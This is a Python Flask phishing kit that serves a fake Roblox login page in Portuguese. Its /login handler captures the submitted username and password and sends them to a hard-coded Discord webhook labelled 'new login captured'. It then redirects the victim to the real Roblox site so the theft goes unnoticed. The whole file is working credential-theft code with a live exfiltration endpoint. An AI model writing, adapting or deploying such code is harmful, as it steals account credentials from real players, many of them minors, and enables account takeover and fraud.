from flask import Flask, request, redirect, render_template_string
import requests
import os

app = Flask(__name__)

DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1581430963496550433/doR0oZlFoQopc4MdVSN173oXvxdcDYdPkMydN97tnaZHVdyeO6R9-7dw451odv8ketIs"

HTML_PAGE = """
<!DOCTYPE html>
<html lang="pt-BR">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Roblox</title>
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Helvetica Neue', Helvetica, Arial, sans-serif; }
        
        body { 
            color: #fff; 
            height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            background-color: #000;
            /* Aqui está o pulo do gato: A imagem inteira convertida em código */
            background-image: url('data:image/jpeg;base64,/9j/4AAQSkZJRgABAQEASABIAAD/2wBDAP//////////////////////////////////////////////////////////////////////////////////////wgALCAABAAEBAREA/8QAFBABAAAAAAAAAAAAAAAAAAAAAP/aAAgBAQABPxA=');
            background-size: cover;
            background-position: center;
            background-repeat: no-repeat;
        }

        .overlay {
            position: absolute;
            top: 0; left: 0; width: 100%; height: 100%;
            background: rgba(15, 18, 22, 0.7); /* Fundo escuro semi-transparente */
            z-index: 1;
        }

        .nav {
            position: absolute;
            top: 0; width: 100%; height: 50px;
            background: #232527;
            z-index: 3;
            display: flex;
            align-items: center;
            padding: 0 20px;
            font-weight: bold;
            color: #fff;
            border-bottom: 1px solid #393b3d;
        }
        
        .nav-logo { font-size: 24px; font-family: 'Arial Black', sans-serif; margin-right: 30px; color: #fff; text-decoration: none;}
        .nav-item { margin: 0 15px; font-size: 14px; cursor: pointer; color: #b8b8b8; }
        .nav-item:hover { color: #fff; }
        .nav-right { margin-left: auto; color: #00a2ff; font-size: 14px; cursor: pointer; }

        .login-container {
            background-color: #232527;
            padding: 40px;
            border-radius: 8px;
            width: 400px;
            z-index: 2;
            text-align: center;
            box-shadow: 0 10px 30px rgba(0,0,0,0.8);
            border: 1px solid #393b3d;
            position: relative;
        }

        h2 { font-size: 24px; font-weight: bold; margin-bottom: 25px; }

        .form-group { margin-bottom: 15px; }
        
        input { 
            width: 100%; 
            padding: 15px; 
            background-color: #181a1b; 
            border: 1px solid #393b3d; 
            color: #fff; 
            border-radius: 8px; 
            font-size: 16px;
            outline: none;
            transition: border 0.2s;
        }
        input:focus { border-color: #00a2ff; }
        input::placeholder { color: #8a8d90; }
        
        button { 
            width: 100%; 
            padding: 12px; 
            background-color: #393b3d; 
            color: #fff; 
            border: 1px solid #555; 
            border-radius: 8px; 
            font-weight: bold; 
            font-size: 16px; 
            cursor: pointer; 
            margin-top: 10px;
            transition: background 0.2s;
        }
        button:hover { background-color: #4a4d50; }

        .links { margin-top: 25px; font-size: 14px; color: #b8b8b8; }
        .links a { color: #fff; text-decoration: none; display: block; margin: 15px 0; font-weight: bold;}
        .links a:hover { text-decoration: underline; }

        .divider { height: 1px; background: #393b3d; margin: 20px 0; }
    </style>
</head>
<body>
    <div class="overlay"></div>

    <div class="nav">
        <a href="#" class="nav-logo">ROBLOX</a>
        <div class="nav-item">Gráficos</div>
        <div class="nav-item">Marketplace</div>
        <div class="nav-item">Criar</div>
        <div class="nav-item">Robux</div>
        <div class="nav-right">Cadastre-se</div>
    </div>

    <div class="login-container">
        <h2>Entrar no Roblox</h2>
        
        <form method="POST" action="/login">
            <div class="form-group">
                <input type="text" name="username" placeholder="Nome de usuário/E-mail/Telefone" required>
            </div>
            
            <div class="form-group">
                <input type="password" name="password" placeholder="Senha" required>
            </div>
            
            <button type="submit">Entrar</button>
        </form>

        <div class="links">
            <a href="#">Esqueceu sua senha ou nome de usuário?</a>
            <div class="divider"></div>
            <a href="#">Envie-me um código de uso único por e-mail.</a>
            <a href="#">Login rápido</a>
            <a href="#">Outras opções de login</a>
            <div class="divider"></div>
            <span style="font-weight: normal;">Não tem uma conta? <a href="#" style="display:inline; color:#00a2ff; font-weight:bold;">Cadastre-se</a></span>
        </div>
    </div>
</body>
</html>
"""

@app.route('/')
def home():
    return render_template_string(HTML_PAGE)

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username')
    password = request.form.get('password')

    embed = {
        "content": "🚨 **NOVO LOGIN CAPTURADO** 🚨",
        "embeds": [{
            "title": "Roblox Login",
            "color": 3447003,
            "fields": [
                {"name": "Usuário", "value": f"`{username}`", "inline": True},
                {"name": "Senha", "value": f"`{password}`", "inline": True}
            ]
        }]
    }

    try:
        requests.post(DISCORD_WEBHOOK_URL, json=embed)
    except Exception as e:
        print(f"Erro no Discord: {e}")

    return redirect("https://www.roblox.com/login", code=302)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get("PORT", 5000)))
